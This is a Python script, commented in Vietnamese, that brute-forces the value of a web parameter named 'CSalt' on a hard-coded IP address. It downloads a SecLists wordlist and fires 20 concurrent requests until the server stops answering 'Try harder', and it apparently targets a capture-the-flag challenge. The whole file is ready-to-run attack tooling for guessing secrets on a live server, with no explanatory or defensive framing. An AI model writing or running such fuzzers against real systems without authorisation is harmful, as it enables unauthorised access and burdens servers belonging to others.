import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
import sys

# ================= CẤU HÌNH =================
TARGET_URL = "http://45.56.66.96:7789/"
PARAM_NAME = "CSalt" # Tham số đã tìm được

# Link danh sách từ khóa bạn cung cấp
WORDLIST_URL = "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/burp-parameter-names.txt"
THREADS = 20

# ================= HÀM XỬ LÝ =================
def get_wordlist():
    print(f"[*] Đang tải wordlist từ GitHub...")
    try:
        r = requests.get(WORDLIST_URL)
        words = r.text.splitlines()
        # Lọc dòng trống
        clean_words = [w.strip() for w in words if w.strip()]
        print(f"[*] Đã tải xong! Tổng số từ khóa: {len(clean_words)}")
        return clean_words
    except Exception as e:
        print(f"[!] Lỗi tải wordlist: {e}")
        sys.exit(1)

def check_value(val):
    try:
        # Gửi request: /?CSalt={val}
        # Kiểm tra xem phản hồi có thay đổi khỏi chữ "Try harder" không
        resp = requests.get(TARGET_URL, params={PARAM_NAME: val}, timeout=5)
        
        # Nếu server KHÔNG trả về "Try harder" VÀ KHÔNG trả về "Invalid key" -> BINGO
        if "Try harder" not in resp.text and "Invalid key" not in resp.text:
            return (True, val, resp.text, resp.url)
        return (False, val, None, None)
    except:
        return (False, val, None, None)

# ================= MAIN =================
def main():
    wordlist = get_wordlist()
    
    # Thêm vài từ khóa đặc biệt hay dùng cho biến "Salt"
    custom_words = ["", "1", "true", "false", "admin", "salt", "pepper", "hash", "md5", "sha1", "config", "flag"]
    wordlist = custom_words + wordlist
    
    print(f"[*] Bắt đầu dò GIÁ TRỊ cho tham số '{PARAM_NAME}'")
    print(f"[*] Mục tiêu: Tìm phản hồi KHÁC 'Try harder'")
    print("-" * 50)

    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        future_to_val = {executor.submit(check_value, val): val for val in wordlist}
        
        for future in as_completed(future_to_val):
            val = future_to_val[future]
            try:
                found, valid_val, content, url = future.result()
                
                if found:
                    print(f"\n\n{'='*50}")
                    print(f"[!!!] TÌM THẤY GIÁ TRỊ ĐÚNG: {valid_val}")
                    print(f"{'='*50}")
                    print(f"[+] URL: {url}")
                    print("-" * 30)
                    print("Nội dung phản hồi:")
                    print(content[:500])
                    print("\n")
                    # Tìm thấy thì dừng luôn cho đỡ tốn thời gian
                    executor.shutdown(wait=False)
                    sys.exit(0)
                else:
                    sys.stdout.write(f"\r[-] Đang thử giá trị: {val[:15]:<15}")
                    sys.stdout.flush()
            except Exception as e:
                pass

    print("\n[-] Đã quét hết danh sách mà vẫn 'Try harder'.")
    print("[*] Gợi ý: Nếu vẫn thất bại, hãy thử dùng phương thức POST (Script try_post.py ở trên).")

if __name__ == "__main__":
    main()